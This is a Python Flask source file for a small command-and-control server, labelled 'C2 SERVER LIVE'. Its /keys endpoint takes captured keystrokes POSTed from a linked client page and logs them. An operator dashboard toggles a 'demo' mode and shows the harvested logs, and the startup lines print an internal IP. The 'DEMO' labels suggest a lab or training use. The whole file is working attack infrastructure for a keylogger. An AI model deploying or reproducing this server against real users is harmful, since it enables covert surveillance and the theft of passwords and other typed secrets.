
from flask import Flask, request, send_from_directory
from markupsafe import escape
from threading import Lock, Thread
import time, os

app = Flask(__name__, static_folder='static')
demo_active = False
logs = []
state_lock = Lock()
cmd_result = "Ready"

def demo_worker():
    while True:
        with state_lock:
            do_work = demo_active
        if do_work:
            with state_lock:
                fake_event = f"[DEMO] {time.time()}"
                logs.append(fake_event)
        time.sleep(3)

Thread(target=demo_worker, daemon=True).start()

@app.route('/keys', methods=['POST'])
def receive_keys():
    keys = request.form.get('keys', '')
    if keys:
        with state_lock:
            logs.append(f"[KEYS] {keys}")
    return 'OK'

@app.route('/static/<path:filename>')
def static_files(filename):
    return send_from_directory(app.static_folder, filename)

@app.route('/', methods=['GET', 'POST'])
def dashboard():
    global cmd_result, demo_active
    if request.method == 'POST':
        cmd = request.form.get('cmd', '').strip().lower()
        with state_lock:
            if cmd.startswith('start'):
                demo_active = True
                cmd_result = "DEMO ACTIVE"
            elif cmd in ('end', 'stop'):
                demo_active = False
                cmd_result = "DEMO STOPPED"
            else:
                cmd_result = f"Unknown: {cmd}"
    with state_lock:
        recent_logs = ''
        for log in logs[-20:]:
            recent_logs += log + ' | '
        status = 'ACTIVE' if demo_active else 'INACTIVE'
    return f'''
<!DOCTYPE html>
<html><head><title>C2</title>
<style>body{{background:black;color:lime;font-family:monospace;padding:20px;}}input{{width:100%;padding:15px;background:#111;color:lime;border:1px solid lime;}}.btn{{padding:15px;background:lime;color:black;border:none;}}pre{{background:#000;border:2px solid lime;padding:20px;height:400px;overflow:auto;}}.msg{{padding:15px;background:gold;color:black;}}</style>
</head><body><h1>🔥 C2 SERVER LIVE</h1><form method=post><input name=cmd placeholder="start/end/stop" autofocus><input type=submit value="GO" class=btn></form><div class=msg>{escape(cmd_result)}</div><h2>LOGS:</h2><pre>{escape(recent_logs) if recent_logs else 'Waiting...'}</pre><p>Status: <b style="color:gold;">{escape(status)}</b></p><hr><a href="/static/c2_client.html" style="color:lime;">→ CLIENT PAGE</a></body></html>
'''
if __name__ == '__main__':
    print("🚀 C2 SERVER: http://10.129.88.92:8080")
    print("📱 CLIENT: http://10.129.88.92:8080/static/c2_client.html")
    app.run(host='0.0.0.0', port=8080, debug=False)
